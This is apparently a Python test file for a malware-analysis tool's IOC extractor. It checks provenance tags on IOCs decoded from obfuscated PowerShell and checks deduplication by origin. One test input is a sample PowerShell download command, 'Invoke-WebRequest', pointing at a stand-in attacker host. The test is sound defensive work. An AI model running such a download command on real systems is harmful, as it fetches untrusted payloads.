from __future__ import annotations

from malguard.security_intelligence.ioc.extractor import ExtractionSource, IOCExtractor


def test_decoded_ioc_has_provenance():
    extractor = IOCExtractor()
    source = ExtractionSource(analyzer="file_scanner", file_path="sample.ps1", file_sha256="a" * 64)
    iocs = extractor.extract_from_text(
        "Invoke-WebRequest http://evil.example/payload",
        source,
        content_origin="decoded",
        decoding_depth=2,
        decoding_technique="powershell_encoded_command",
        transformation_sequence=["powershell_encoded_command"],
        source_location="sample.ps1",
    )
    assert iocs
    ioc = iocs[0]
    assert ioc.content_origin == "decoded"
    assert ioc.decoding_depth == 2
    assert ioc.decoding_technique == "powershell_encoded_command"
    assert "decoded" in ioc.tags


def test_original_and_decoded_iocs_not_deduped_together():
    extractor = IOCExtractor()
    source = ExtractionSource(analyzer="file_scanner", file_path="sample.ps1", file_sha256="a" * 64)
    original = extractor.extract_from_text("http://evil.example/a", source, content_origin="original")
    decoded = extractor.extract_from_text("http://evil.example/a", source, content_origin="decoded")
    # deduplicate_iocs includes origin in key; combining should keep both
    from malguard.security_intelligence.ioc.normalizer import deduplicate_iocs

    combined = deduplicate_iocs(original + decoded)
    origins = {i.content_origin for i in combined}
    assert origins == {"original", "decoded"}
